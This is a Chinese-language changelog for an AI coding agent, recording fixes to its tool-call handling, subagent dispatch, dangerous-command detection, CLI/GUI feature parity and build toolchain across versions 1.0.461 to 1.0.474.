- 验证：`cargo test -p sinocode-core` 2035 + 59 + 13 + 5 全通过 0 失败；
  `cargo check --workspace` 无错误。

## [1.0.474] — 2026-10-15

### 修复：工具执行成功但结果被历史修复误删（9 处「工具调用未完成」占位符）

- **背景**（1.0.472 会话实证，`session_202610150656284760001` 等 3 个会话共 9 处）：
  `read_file` / `edit_file` / `run_command` 等调用的事件显示
  `ToolCallFinished(success=true)` 已发出、真实结果也曾入列，但下一轮历史里只剩
  「工具调用未完成：未收到有效的工具执行结果」占位符；prompt token 实测仅 +234，
  证明结果在下一轮 repair 前已被删除。
- **根因**：`step_decide` 在 assistant(tool_calls) 已入列、tool 结果尚未 push 的
  窗口注入 system 提示（只读重读打转收敛提示 `ChatMessage::system(&hint)` 等）；
  下一轮 `repair_unpaired_tool_calls` 第 2 步的**严格顺序判定**把夹在中间的 system
  视为隔断，误删其后的真实 tool_result，第 3 步再补上占位符。GUI 保存会话时过滤
  system 消息，故会话文件里看不到这条插入的提示（分析时的假阴性来源）。
- **修复 1**（`agent.rs` repair 第 3 步）：补占位前先 `tool_result_store::get_result`
  取回全量真实结果（`finalize_tool_call` 执行时已存入），命中即无损恢复并附
  「已从本地完整结果存储恢复」说明；未命中才补占位，且文案改为可行动指引
  （用相同或更完整参数重新调用 / `read_tool_result` 取回），不再只报"未收到"。
- **修复 2**（`agent.rs` step_execute 尾部）：新增配对安全网——本轮已执行的
  tool_calls 若缺失配对 tool 结果而 store 命中，同迭代内立即补回，不等下一轮
  repair；store 无结果的（异步未完成）留给 repair 兜底，避免给未完成调用写占位。
- 验证：`cargo test -p sinocode-core -p sinocode-tools` 2029 + 563 全通过 0 失败。

### 工具调用参数硬约束（用户要求）

- **系统提示词**（`context.rs`「工具使用」段首条）：新增硬约束——调用任何工具之前
  必须先准备好该工具的**全部必要参数**，逐项核对参数说明中的必填项，缺任何一个
  必填参数就禁止发起调用，先补齐参数来源；不得用空串/占位符冒充必填值。
  新增回归测试 `test_system_prompt_requires_all_required_args_before_tool_call`。
- **执行期防护补全**（`agent.rs` process_tool_calls 路径，收尾此前未完成的半成品）：
  空参数调用一律 Skip 并回「请提供必填参数」；`required_params` 缺参检查接线到
  `Self::required_params`（此前调用点与字段初始化均缺，无法编译）；fan-out 重复
  拦截移到参数守卫之前，保证拦截语义优先反馈给模型。

### 批次进度文案：禁止 Start-Sleep 轮询等待子代理

- `tool_result_store.rs` `render_running` 结尾新增【等待方式】：明确禁止用
  `Start-Sleep`/循环 sleep 轮询等待子代理（纯空转且烧 token），直接结束本轮回复
  即可，批次完成后系统自动回填结果并恢复工作流。

### 工程修复（编译损坏 / 改名遗留）

- `agent.rs`：补上 `tool_params` 缺失的闭合括号；`AgentLoop::new` 中误加的
  `self.*` 赋值改为在 `Self { ... }` 初始化器中设置 `consecutive_tool_calls`/`locked`；
  `record_tool_call` 尾截断改用 `get_mut`（原索引写法类型不匹配）。
- 改名遗留测试修正（`cncoder`(10 字符) → `sinocode` 后长度/距离假设失效）：
  `process_title` 两处截断断言（前缀 `sinocode:c:` 实为 11 字符）、
  `suggest_path_correction` 根名拼写错误用例（`coder`→`sinocode` 距离超阈值，
  改为 `sinoocde`/`sinocod`）。
- GUI 构建：清理 tauri 构建脚本陈旧缓存（内嵌旧路径
  `D:\develop\cncoder\target\...` 导致 build script 读取失败），`cargo check
  --workspace` 恢复通过。

## [1.0.473] — 2026-10-15

### 修复：子代理"派发话术"被网关截断后仍被当最终回复（任务零产出静默完成）

- **背景**（会话 `session_202610142017044380000` 实证）：模型在 `reasoning_content` 里
  已完整规划好 4 个子代理的任务分工，正文只写到引子的冒号就被掐断——
  「…按关注点切分（前端架构 / Rust 后端 / 工程化与测试 / 性能与体验），互不重叠：」
  `tool_calls` 一个都没流出来，任务却直接 `Completed`；用户连发三次
  「你再派出若干个子代理」才勉强推进。
- **根因**：z-ai 系网关（glm 系模型）的 SSE 流**从不发送 `finish_reason`**（该会话
  106 轮推理全部为 `None`），且会在模型刚要发出工具调用的瞬间"干净地"关闭流。
  于是 `collect_stream` 的 `stream_interrupted` 哨兵（只在 `Err` 分支设置）不触发，
  `classify_assistant_step` 对 `finish_reason=None` 又无任何防御，第 8 步落到 `Final`。
  v1.0.471 新增的 `looks_like_task_intent` 短语表按**开头**匹配，捕不到
  「好，这次按…」这类以语气词起头的过渡话术（历史会话另有两例同类截断）。
- **修复 1**（`crates/cncoder-core/src/agent.rs`，`collect_stream`）：流循环**干净结束**后，
  若 `finish_reason.is_none()`、本轮无工具调用、且正文以**延续性标点**
  （`：`/`:`/`，`/`,`/`、`）结尾，则补 `Some("stream_interrupted")` 哨兵并推 `Warning`
  事件——正常完成的回复不会以这些标点收尾，命中即说明模型正要往下写就被掐断。
  有意排除：本轮已收到工具调用的（那句「…如下：」后面确实跟着结构化调用，误判会把
  整批合法调用按「截断批次一律不执行」过滤掉，反而毁掉正常流程）、`rule_trigger`
  命中的 break（由 step_infer 注入提醒后重试）、用户取消（应保留已生成内容收尾）。
- **修复 2**（同文件，`classify_assistant_step` 新增第 6.5 步 + 共用判据
  `content_ends_mid_sentence`）：作为上游哨兵缺失时的下游兜底——`finish_reason=None`
  且正文以延续性标点收尾即判 `ThinkOnly` 走有界续写（最多 6 次重试），不再落 `Final`；
  provider 明确给出 `stop` 时仍信任协议字段，不按内容形态干预。
- 有界性：误判（最终回复恰以冒号结尾等罕见情形）最多触发 3 次自动续写 / 6 次
  ThinkOnly 重试后正常收尾，不会死循环。
- 验证：新增单测 `test_content_ends_mid_sentence`、
  `test_classify_finish_reason_none_with_trailing_colon_is_not_final`（含"正常句号收尾
  仍判 Final"与"provider 声明 stop 时不干预"的反例）、端到端
  `test_collect_stream_marks_interrupted_on_clean_end_without_finish_reason`（mock 流驱动
  `collect_stream`，同时锁定"句号收尾不补哨兵"与"本轮已有工具调用不补哨兵"两条反例）；
  `cargo test -p cncoder-core --lib` 2028 通过 0 失败。

## [1.0.472] — 2026-10-15

### 修复：发布脚本 token 回退路径笔误（CHY → CY）

- `scripts/publish.ps1`：本机实际用户名是 `CY`，原回退路径写成
  `C:\Users\CHY\.gitee_token` 永远取不到 token。改为
  `C:\Users\CY\.gitee_token`（`GITEE_PAT` 环境变量优先级不变）。

## [1.0.471] — 2026-10-15

### 修复：子代理"口头承诺派发但未真正调用工具"导致任务静默终止

- **背景**（会话 2026-10-04 实证）：模型在 `reasoning_content` 中已规划好子代理任务，
  但正文只输出一句"现在并行派发 N 个子代理…"的过渡话就结束本轮，`tool_calls` 为空，
  被 `classify_assistant_step` 判为 `Final` 静默终止任务；若发生在上下文压缩之后，
  折叠摘要里"子代理超时/回填"的历史叙述还会被模型泛化成"别再派子代理"，
  使后续轮次只复述旧结论而不实际调用 `run_subagents_parallel`。
- **修复 1**（`crates/cncoder-core/src/agent.rs`）：`looks_like_task_intent` 短语表
  新增 15 个短语（"现在/接下来/随后/马上/稍后/即将/派发"及英文 "now i"、"next i"、
  "then i"、"dispatch"、"about to"、"let's" 等），覆盖"现在并行派发…"类过渡句；
  该类语句若伴随空 `tool_calls`，将被正确判为 `TextToolCall` 触发重试而非静默 `Final`。
- **修复 2**（`crates/cncoder-core/src/context.rs`）：`snip_compact_if_needed` 折叠
  摘要头部新增一行 `[子代理派发状态: ...]` 声明——统计折叠范围内
  `run_subagents_parallel` 的调用次数，为 0 时明确写"从未派发，若需并行探索须重新
  实际派发"，>0 时写"曾派发 N 次，已回填结论可复用，新探索须重新派发"，消除
  "结果已拿到、别再碰"的误导。
- 验证：`cargo check -p cncoder-core` 通过；新增单测
  `test_looks_like_task_intent_dispatch_promises`、现有 `subagent_batch`（5 条）、
  `snip_compact`（2 条）测试均通过。

### 修复：GUI 自更新批处理脚本中 `%VERSION%` 重定向的批处理解析坑

- `gui/src-tauri/src/update.rs`（NSIS 脚本模板）：`echo %VERSION%> "file"` 在批处理
  中因 `%` 与 `>` 紧邻被误解析，改为 `echo %VERSION% > "file"`（补空格）修复
  `update_success.json` 写入。

### 杂项

- `.gitignore`：排除 `tests/session_*.json`（历史会话 dump，不入库）。

## [1.0.470] — 2026-10-14

### 修复：文件变动条行数统计误报（"很小修改"被显示成 +7524 -7524）

- **根因**：GUI 层对 unified diff 文本逐行反推 +/- 行数（`count_diff_lines(patch, prefix)`），
  误把 hunk 头 `@@ -a,b +c,d @@` 里的 `+`/`-` 及文件全量替换（CRLF 未归一化、旧内容空）
  计入，导致"改几行"被报成整文件 `+N -N`。
- **修复**：`cncoder-core` 的 `FileDiff` 结构体新增 `lines_added`/`lines_removed` 精确字段，
  由核心层基于 TextDiff ops + 行尾归一化计算（`build_file_diff` 统一返回）；
  GUI 层（`convert_checkpoint_diff` / `get_session_changes` / `diff_session_file`）
  全部改为直接读取该字段，不再反推 patch 文本；删除 GUI 本地的粗糙 `count_diff_lines`。
- 验证：`cncoder-core` 全量单测 2024 通过，含 43 条 checkpoint diff 相关测试。

## [1.0.469] — 2026-10-14

### 修复：用户手工中断后不再误弹"任务完成"通知

- `gui/src/hooks/useAgent.ts`：`done` 事件此前**无条件**调用 `notifyTaskComplete()`。
  用户点停止时 `stopInference()` 只是乐观重置前端 `isRunning`，后端取消完成后仍会
  发出 `done`，于是右下角照样弹"✅ 任务完成"——中断被误当成完成。
- 修复：新增 `manualStopRef` 同步标记本轮是否被手工中断——`stopInference()` 置位、
  `done` 处理器据此跳过完成通知、`sendMessage()` 新一轮开始时重置。
  行为：手工中断不弹；正常完成照常弹；中断后的下一轮正常完成照常弹。

### 优化：系统提示词整合排障纪律（治"反复啰嗦、推进缓慢"）

- `crates/cncoder-core/src/context.rs`（`DEFAULT_SYSTEM_PROMPT`）：不新增段落，
  把排障纪律精简为 3 句并入既有条目：
  - 工作原则第 2 条「先定位再动手」：先读日志/实际输出定位到具体错误行再下结论，
    禁止未读日志凭猜测反复试；同一假设验证失败一次即弃。
  - 工作原则第 3 条「规划前先探索」：路径先 `Test-Path`/`Get-ChildItem` 确认再写，
    禁止凭记忆假设路径；用户提到的文件名第一次就确认存在性。
  - 「节约 token」段：每轮只输出「新信息 + 下一步行动」，禁止长篇猜测式推理，
    不重复上轮内容，推理超 3 句先读日志再说话。
- 背景：近一天历史会话实证——排障时对同一问题连猜 20+ 轮（不读日志）、产物路径
  误判 3-4 次、用户三次纠正才找对脚本名，5 小时完成本应 30 分钟的工作。
- 验证：`test_system_prompt_requires_exploration_before_planning`、
  `test_system_prompt_requires_list_newline` 均通过；`tsc --noEmit` 通过。

## [1.0.468] — 2026-10-14

### 体验：CLI 补齐 GUI 已有的 4 项用户级 MCP 能力（`LazyUserMcpHub` 接入 CLI）

v1.0.467 已实现 GUI 侧用户级 MCP（`mcp_servers.json` 持久化 + 设置页 + `LazyUserMcpHub`
按需中枢 + schema 缓存暴露 + 冷启动诊断），但 CLI 仍停留在"只读项目级 `.mcp.json`、
直接 `McpClient::new` 启动"。GUI 里配的 Tavily/Playwright 等用户在 CLI 用不上。

本次改造，CLI 接入同款按需中枢，4 项差距一次补齐：

- **差距 1（CLI 挂用户级配置）**：`main.rs` 新增 `ReplSession::load_user_mcp`，
  读 `%APPDATA%\cncoder\mcp_servers.json`（与 GUI 设置页同一份文件，schema 一致），
  挂 `LazyUserMcpHub`，与 `load_plugin_mcp` 共享 `executor.mcp_clients_handle()`
  的 `SharedMcpClients`。文件不存在/空对象 → 静默跳过；解析失败仅 warn 不阻断 CLI。
  调用点在 `load_mcp_clients` / `load_plugin_mcp` 之后（main.rs:7379）
- 工具冷启动由 `mcp_call_tool` 命中 `mcp__{name}__` 前缀时经 `ensure_active` 触发
  （复用 `LazyUserMcpHub::ensure_active`，start + list_tools 握手 + 推共享 clients +
  刷 schema 缓存），语义与 GUI 完全一致：模型首次调用即拉子进程，空闲 600s 回收
- **差距 2（schema 缓存暴露工具清单）**：`LazyUserMcpHub::cached_tools_snapshot`
  读 `McpSchemaCache`，冷启动未发生前也能把工具定义进 prompt（无需拉子进程即让模型
  知道有这些工具可用）；schema 缓存目录 `%APPDATA%\cncoder\mcp_schema_cache`
- **差距 3（按状态/类型过滤诊断）**：`LazyUserMcpHub::statuses` 返回每个服务器的
  `active` 态，设置面板/CLI 诊断均可展示"是否已冷启动"；`ensure_active` 失败时返回
  `start_failure_hint`（包名 404、命令未安装、超时等真实原因），不再只给"连接失败"
- **差距 4（CLI 直接调用）**：CLI 侧 `mcp_call_tool` 走 `ensure_active` 通路，
  模型首次调用即冷启动，无需先 `mcp_list_servers` 拉子进程

验证：全 workspace `cargo check` 完整编译通过（2m00s，含 tauri / larksuite /
cncoder-cli，无任何错误）。

### 构建噪音：本机裸 `cargo` 报 `link.exe not found` 的源头修复

`rust-toolchain.toml` 此前把 `targets` 首位放 GNU，注释声称"裸 cargo 默认走
GNU"——这是**错误认知**：`targets` 字段只声明「要安装哪些 target」，不改变
默认构建目标；默认目标由 toolchain 的 host（`x86_64-pc-windows-msvc`）决定，
本机 MSVC 工具链缺 `link.exe` 且无管理员权限装 VS Build Tools，故裸 cargo
一律报 `link.exe not found`。本次从源头消除：

- `rust-toolchain.toml`：`channel` 由 `stable`（MSVC host）改为
  `stable-x86_64-pc-windows-gnu`——rustup 自身全程用 GNU rustc，build script
  与链接不再碰 MSVC
- 新增 `.cargo/config.toml`：`[build] target = "x86_64-pc-windows-gnu"` +
  `[env]` 自动带 WinLibs UCRT MinGW 的 `CC/CXX/AR`（编译 SQLite 等 C 依赖）、
  `RUSTFLAGS` 静态链接 CRT、独立 `CARGO_TARGET_DIR`、`PROTOC` 指向项目自带
  `.cncoder/protoc/bin/protoc.exe`（GUI 侧 larksuite-oapi-sdk-rs build script
  缺 protoc 的另一类噪音一并消除）；所有 `[env]` 项 `force = false`，保留
  `.cncoder/*.ps1` 既有显式覆盖能力
- 效果：裸 `cargo check/build/test` 全程走 GNU 通路，`link.exe not found`
  与 `protoc not found` 两类构建噪音彻底消失

### 修复：`cargo test` 时 GUI 二进制「无法定位程序输入点」弹窗

`gui/src-tauri/build.rs` 补一条 `cargo:rustc-link-arg`（覆盖 bin/tests/examples
全部链接目标）指向 tauri-build 生成的同一份 `OUT_DIR/libresource.a`。此前
Common-Controls v6 清单只链给 bin 目标，lib 单元测试 / e2e_test 示例等缺少
清单的二进制启动即被加载器拦截（rfd 静态导入的 `TaskDialogIndirect` 在
comctl32 v5.82 下解析失败）。bin 目标因此重复链接产生 duplicate leaf 警告，
属预期、无害。

## [1.0.467] — 2026-10-13

### 观感：后台命令「已执行完成」不再染黄——退出码 0 改走中性 System 事件

昨日发布时看到的黄色提示 `后台命令"…"已执行完成（退出码 0）` 的根因：
后台看护任务在进程结束时（`agent.rs` 后台 watchdog 分支）**无论退出码 0（成功）还是非 0，
一律发 `AgentStreamEvent::Warning` + `publish_error(sid, "background_watchdog")`**——
成功被当成告警/错误推送，前端 Warning 一律渲染黄色（`--warning` 色），观感像"出问题了需介入"。

- 改为：退出码 0 发 `AgentStreamEvent::System`（代码注释已明确 System 语义为"成功/中性，
  前端以灰色信息框展示，不用警告色"），且不再走 `publish_error` 错误总线；
  仅退出码非 0 / 取不到退出码才保留 `Warning` + `publish_error` 的警示通路
- 前端 System 事件渲染通路（`chatTransformers.ts` / `ChatPanel.tsx` / `sessionExport.ts`
  的 `case "system"`）本就存在，无需前端改动
- 结果回填给模型的语义（`AsyncToolOutcome::success/failure`）不变，仅调整面向用户的事件观感

### 修复：「插话」被忽略——用户运行中补充消息注入后弱模型沿惯性收尾

用户反馈：agent 工作期间发"插话"消息，内容发出去了但 LLM 似乎没看到、被忽略掉了。

根因：插话经 `queue_user_steer` 入 soft_interrupt 队列后，在迭代边界 / G14 工具后 /
收尾态兜底三个消费点被 `inject_soft_interrupts` 注入为一条**普通 user 消息**。
弱模型收到这条补充指令后，常沿当前任务的惯性直接收尾，实质忽略了它——
"看到但不回应"。

- `inject_soft_interrupts`（`agent.rs`）：凡注入含 `UserMessage` 插话，额外追加一条
  user 级 `<system-reminder>` 强提醒，明确"请优先处理并回应这条插话；回应后继续原有
  任务，不要因插话丢失此前进度或直接结束本轮"，模型对 user 角色的 reminder 识别最好
- 一处改动覆盖 G14 / 迭代边界 / 收尾兜底三个消费点

---

### 体验：`@` 引用「技能」二级菜单——名称显示全、描述占余位

- 描述文案：一级类型候选里「技能」项的说明由 `引用已安装的技能（插件管理安装）` 改为
  `引用已安装的技能（点击显示）`（`refAutocomplete.ts`）
- 二级菜单条目布局（`ChatPanel.tsx`）：技能名（`c.label`）原与描述同用 `truncate`，
  两列各占一半，技能名常被截断显示不全。改为技能名 `shrink-0` 不被压缩、完整显示，
  描述占名称之后的剩余空间（`shrink min-w-0 truncate`）超长才省略
- 菜单高度：skill 模式由写死 `max-h-[650px]` 改为 `max-h-[70vh]` 随视口自适应，
  技能多时配合 `overflow-auto` 内部滚动可全部看到（其它类型仍 `max-h-48`）

---

## [1.0.465] — 2026-10-13

### 体验：GUI 界面边框/分隔线整体调淡，降低条块割裂感

针对界面上"条块分隔太明显"的观感问题，对 `gui/src/index.css` 做克制性微调（不动组件代码）：

- 三套主题（深色 / 浅色 / 高对比度）的 `--border` / `--border-hover` / `--divider` 各调淡一档，
  统一弱化 200+ 处 `border-border` 用法带来的硬骨线；`--border-active` 保留较高对比，
  不影响 focus/active 交互态的可达性反馈
- 通用类 `.panel-header` 底部分隔线由 `border-border` 改用更柔和的 `border-divider`，
  进一步削平面板头与内容区之间的割裂
- 配色语言不变：仍为"中性灰背景 + 深青强调"，未引入新色相

---

## [1.0.464] — 2026-10-13

### 修复：任务「假完成」——模型退化的 `<tool_use>` 文本工具调用无人接管（本次排查最严重缺陷）

线上事故（会话 `session_202610131227183000001` 消息 [265]，13:10:06）：DeepSeek-V4.1-Flash
把本该走原生 tool_call 通道的 `run_command` 退化成纯文本输出，且开闭标签不配对——
开标签 `<tool_use>`、JSON 载荷、一行误写的 tool_call 结尾闭合标签、末行 tool_use 结尾闭合标签，
`finish_reason` 为空（流无正常结束标记）。

修复前五层文本兜底解析器（to=functions / tool_call / DSML / minimax / invoke 锚点）与
高置信度锚点判定均不识别该形状 → `tool_calls` 为空 → `has_tool_calls=False` → 分类器判
Final → Done。任务带着一个**从未执行的命令**「假完成」（原会话最后一轮即此症状，工具调用
原样出现在 Done 输出里）。

- 新增第六解析器 `parse_tool_use_format`：容错解析 `<tool_use>` 块（闭标签缺失退化读到文末、
  块内第一个平衡 JSON 即载荷、`arguments` 兼容对象/字符串两种形态、按消费区间整块剥离防残留），
  接入 `recover_text_wrapped_tool_call` 格式链；
- `has_unparsed_tool_call_markers` 补 `<tool_use>` 标记（recover 落空时诊断日志可见协议漂移）；
- `looks_like_tool_call_anchor` 识别「`<tool_use>` + JSON 载荷」→ 判 TextToolCall 重试而非
  Final——双保险：即便将来解析再度失手，也不会静默收尾；
- 测试 `repro_tool_use_degenerate_block_is_recovered` / `repro_tool_use_block_triggers_anchor_retry`，
  事故样本与会话原文**逐字节一致**（372B 比对校验），cncoder-core repro 全系 7 个通过。

### 修复：危险命令误杀——`winget source list` 被当成 shell 内建 `source` 执行

事故（同会话 [41]/[133] 两次）：`is_dangerous_impl` 的裸令牌检测
`has_bare_call(..., ["eval","exec","source"], false)` 只看**紧邻**前置字符（空格即命中），
`winget source list` 里作为参数的 `source` 被误判为 shell 内建调用，整条命令遭「危险命令被
阻止」硬拦截，agent 的常规 winget 排查连续两次失败、绕路耗时。

- 新增 `has_shell_builtin_call`：沿空白回退找真实前置字符——语句开头、分隔符
  （`;` `|` `&` `(` 换行）之后、引号内（`bash -c "eval …"` 嵌入执行）仍拦截；
  命令词后的参数位置（`winget source…`、`$eval`、`->exec`、`curl_exec(`）放行；
- 测试 `test_not_dangerous_source_as_argument`（含事故现场两条真实命令 + 5 条正反例），
  cncoder-tools `is_dangerous` 全系 10 个通过。

### 排查结论：`read_file` 一次「失败」属正确行为（非缺陷）

同会话 [14]/[15]：模型传入 `gui/src-tauri/main.rs`（实际在 `gui/src-tauri/src/`），read_file
按设计报「文件不存在」并列出三个候选（含正确路径），模型 2 秒后自纠重读成功。工具侧无需改动。

### 本地无 MSVC 的 GNU 工具链打包通路（原打包任务 34 分钟失败的根因与解法）

1. 本机无 `link.exe`（未装 VS Build Tools 且无管理员），`rust-toolchain.toml` 又锁定 MSVC →
   直接调 gnu cargo 仍被 rustup 代理回 MSVC 工具链 → E0463（缺 gnu core std）与
   `link.exe not found` 双重失败。**解法：`RUSTUP_TOOLCHAIN=stable-x86_64-pc-windows-gnu`
   强制覆盖**（实测 cncoder-core 1m32s 编译通过）；
2. `cncoder-gui` 的 `crate-type` 含 `cdylib`，全量导出符号 183711 个超 PE/DLL 65535 上限
   （GNU ld 与 rust-lld 均报错）。**解法：`cargo build --bin cncoder-gui`**——桌面产物是 exe
   不需要 cdylib，已产出 36.4MB `cncoder-gui.exe`；
3. 可复现脚本 `.cncoder/gui_gnu_build.ps1`（RUSTUP_TOOLCHAIN 覆盖 + WinLibs CC/CXX/AR +
   protoc + rust-lld + 独立 CARGO_TARGET_DIR，零全局配置污染）。

## [1.0.463] — 2026-10-13

### 修复：CLI 与 GUI 能力对齐（对照审计后补齐）

逐项对照 GUI（设置页/Tauri commands）与 CLI（`cncoder-cli`）的功能面后，修复一批
「配置写得进、CLI 运行时不生效」及功能缺口：

- **权限配置全量接线（最重要）**：CLI 交互模式此前硬编码 `auto_approve_low_risk: true`
  且从不设置 `permission_mode`（恒为默认 recommended）——用户在 `~/.cncoder/config.toml`
  或 `cncoder config set` 里改的权限配置对 CLI 完全无效（GUI 同一配置正常生效）。
  现 `try_create_agent_loop_with_reason` 以 `config.agent`（完整 AgentLoopConfig）为基底，
  仅覆盖 CLI 运行时字段；`/batch` 子任务同样接线。随之生效的还有：推理/会话/流式超时族、
  压缩阈值、输出风格、逐工具权限 `tool_permissions`、信任工具、自动化开关
  （auto lint/test/commit/fix）、cost/token 上限等 20+ 配置项。
- **ToolContext 对齐 GUI**：`permission_mode`（此前硬编码 "recommended"）、
  `command_idle_timeout_secs`（此前硬编码 180）、`allowed_commands` 命令白名单
  （此前恒 None）全部改读用户配置。
- **`/permissions mode <strict|recommended|relaxed|full>`**：新增权限模式运行时切换
  （executor 经新增 `permission_mode_handle()` 即时生效，AgentLoop 审批阈值重建生效），
  对齐 GUI 安全页四档切换。
- **`/resume` 斜杠命令**：崩溃恢复提示一直引导「使用 /resume {id}」但命令并不存在
  （只能退出加 `--resume` 重启）。现实现 `/resume last` 与 `/resume <id>`，语义与
  启动期一致（重建引擎 + 回灌历史 + 子代理重注入）。
- **`/compact` 升级为 LLM 摘要**：此前只做「保留 system + 最近 4 条」的本地裁剪，
  早期上下文信息全部丢失；现优先走 core `ContextManager::compact_conversation_direct`
  （与 GUI 同一条 LLM 摘要路径），provider 不可用或失败时降级本地裁剪，绝不丢历史。
- **重建引擎回灌对话历史**：`rebuild_agent_loop`（/model 切换、/style 等）此前不调用
  `set_messages`，`run_single` 又只接收本轮 prompt——切模型后模型丢失全部上文
  （GUI 切模型是保留历史的）。现重建后统一回灌。
- **`/style` 真接线**：此前只改本地展示字段，output_style 从不进系统提示词（纯装饰）。
  现同步进 AgentLoopConfig 并重建引擎，输出风格真正影响模型行为。
- **`/mode` Agent 任务模式**：新增 build/plan/compose/review/debug 五档任务模式
  查看/切换（`AgentMode::parse_str` + `set_agent_mode` 注入引擎），对齐 GUI 的
  mode_get/mode_set 状态机。
- `plan_mode` 尊重配置：`--plan` 标志或 `config.agent.plan_mode` 任一为真即进入计划模式。

测试：cncoder-cli 55 全过、cncoder-tools 560 全过（含 permission_mode 新句柄）、
cargo check 零错误；clippy 无新增告警。

### 修复：市场安装插件「成功却不可见」双根因

- **集合类条目整仓复制**（anthropic-skills 市场全部条目等 `path:"./"` 清单）：旧逻辑把整个
  仓库复制进 `~/.cncoder/skills/<条目名>/`，根目录无 SKILL.md → 加载器不认 → 绿色安装成功
  提示 + 已安装列表永远看不到（用户 19:4x 连续实测：装了卸、卸了装）。新增
  `resolve_installable_dir` 统一解析：插件包→整包装 / 根有 SKILL.md→原样 / 条目名匹配
  子目录→装子目录 / 全仓唯一技能→自动装 / 多技能且名不匹配→明确报错列候选，杜绝幽灵
  安装；落盘后校验标记文件（SKILL.md / plugin.json），失败清理并报错，保证
  「绿提示 ⟺ 列表可见」。同步删除被取代的 find_skill_dir 死函数。
- **agents/*.md 从不加载**（用户刚装的 code-simplifier 纯 agent 包不可见）：compat 层只扫
  `subagents/*.json|yaml`，Claude Code 插件包格式的 `agents/*.md` 全部不可见（本地 4 个
  老包内的 agents/ 同样漏加载）。现归一化为 SubagentConfig 进入「已安装」列表，并对同名
  subagent 去重（实测 code-simplifier.md 在两个包中都存在，不去重会重复显示）。

### 新增：@技能 显式引用（技能使用显式化）

- 输入框 @ 菜单新增「技能」类（文件/符号/文档/URL 之外第 5 类）：`@skill:<名称>` 在发送时
  自动展开为该技能 SKILL.md 的完整正文（`<skill>` XML 标签包裹），让模型**明确**按该技能
  的工作流程执行——区别于系统提示里仅列元数据、由模型自行决定是否加载的被动方式。
  作用于当轮用户消息上下文，不进系统提示，不击穿前缀缓存。技能未找到时给出
  「去插件管理查看」的操作引导。
- 后端新增 `list_installed_skills` 命令供候选补全（插件运行时全量技能元数据，按名排序）。

### 修复：CLI 任务能力对照 GUI 的剩余差距（@ 引用 / 技能发现 / 图片）

- **CLI 的 @ 引用全部不生效（最关键）**：GUI 走 `AgentLoop::run()`（内含
  `expand_references_in_text`），CLI 交互 / `-p` / 管道 / `/batch` 全走 `run_single()`，
  而 `run_single` 此前**没有任何引用展开**——CLI 里手输 `@skill:`/`@file:`/`@folder:`/
  `@symbol:`/`@docs:`/`@url:` 全部只是普通文本，刚落地的「@ 技能显式引用」在 CLI 完全无效。
  现 `run_single` 以与 `run()` 完全相同的顺序接入展开（先展开引用 → 原文检索记忆 →
  记忆折叠进展开文本），两条入口行为对齐。
- **新增 `/skills` 斜杠命令**：终端没有 @ 补全弹窗，用户无从知道已装技能的准确名称。
  该命令以 PluginRuntime 元数据为权威来源全量列出技能（名称/描述/标签/触发词），
  并在末尾给出 `@skill:<名称>` 显式调用语法与一行示例；已加入 Tab 补全与 `/help`。
  `/help` 同步文档化全部 @ 引用语法。
- **CLI 新增 `@image:<路径>` 多模态输入**：GUI 有选图/粘贴入口，CLI 此前零图片能力。
  现发送前提取消息中的 `@image:` 引用（多张、相对路径相对项目根、png/jpeg/gif/webp、
  单张 20MB 上限），base64 编码后经 `set_initial_images` 以多模态块注入；模型不支持图片
  （`router.supports_images`）或文件读取/格式错误时中止本轮并明确报错，不静默丢图。
  3 个新增单测（纯文本透传 / 正常加载去标记 / 缺文件与坏扩展名报错）。

### 修复：文件工具「路径不存在」报错噪声 + 拼写纠错缺失（根因修复会话 21 次工具失败）

- **相似文件「did you mean」建议噪声**：`read_file` / `search_files` 的相似文件建议逻辑
  （`similar_candidate_matches` + `find_similar_files` 同源匹配）用双向子串包含判定，但**未对
  极短候选 stem 设下限**——目标 `changelog` 含单字符 `r`/`u`，于是把 `E:\tmp\r.json`、
  `novel_reader\nouse\u.xml` 这类无关文件当相似建议抛给模型，反而误导。现要求候选 stem 至少
  3 字符才参与模糊匹配，噪声建议消除。
- **根目录拼写错误无任何纠错引导（会话主因）**：2026-10-13 会话中模型把项目根 `cncoder`
  写成 `coder` / `cocoder`，导致 `read_file` / `list_directory` / `search_files` 连续 21 次
  「路径不存在」失败；工具虽正确拒绝，但**报错里没有可纠正的提示**，模型原地打转十余轮才靠
  `glob` 自救。新增 `suggest_path_correction`：当请求路径不存在、但其最深存在祖先下的**第一个
  缺失分量**与某个兄弟目录/文件仅差 1~2 字符（Levenshtein，阈值随名长放宽封顶 3）时，给出
  最可能的正确完整路径（如 `E:/develop/cncoder/...`），让模型一轮内纠正。
  已接入 `read_file` / `edit_file` / `search_files` / `list_directory` 四类「路径不存在」报错
  （追加「你是不是把路径写错了？实际存在的相近路径是 '...'」提示）。**仅给建议、绝不自动改写
  路径**，避免误读/误写错误文件。
- 测试：`similar_candidate_matches` 拒极短候选 + `suggest_path_correction` 纠正
  `coder`/`cocoder`→`cncoder` / 无相近兄弟时返回 None，共 3 个新增回归用例。

### 修复：斜杠系统命令从「假动作」变「真执行」

- GUI 里 /clear /save /export /rewind /undo /redo /compact 七个命令原本只是把
  「请LLM代为执行」的一句话发给模型——模型没有对应能力，全是假动作（/clear 根本不清空、
  /export 无从导出……CLI 侧本就真实现，GUI 缺失）。现直接调用对应基础设施：
  /clear 真清空上下文+快照+持久化、/save 强制落盘、/export 写入 `~/.cncoder/exports/`
  （MD / `--json`）、/undo /redo 走执行器共享撤销栈、/rewind 复用回退命令（`/rewind list`
  列出检查点）、/compact 复用压缩命令（运行中入队软中断、空闲直接压缩）。
- 执行结果经新增的 `AgentStreamEvent::System` 事件回显为对话中的灰色信息框
  （实时与重放双路径一致）。

### 修复：设置页「加载配置中...」过长

- 根因：挂载时对 provider `/models` 端点的**网络请求**被 await 在加载态结束之前——每次
  打开设置都要等一轮网络往返（境外端点动辄数秒甚至超时）。现在配置读取完成即展示页面，
  实时模型列表改为后台异步刷新、回来后自动更新下拉框。

### 修复：设置快捷键在纯交互模式下失效

- `Ctrl+,`（命令面板中已列出）的全局监听缺 `handleOpenToolTab` 依赖：该函数随 focusMode
  变化身份，监听器捕获首帧闭包（focusMode 恒 false）→ 纯交互模式下设置页在被隐藏的
  编辑器区打开，用户看不到任何反应。补依赖后任何模式下都能正确打开设置。

## [1.0.461] — 2026-10-12

### 修复：MCP 服务器添加失败只有"启动超时"的问题 + Tavily 包名 404

- **修复 Tavily 一键填充包名错误（导致必然超时）**：设置页预置与文档示例用的是
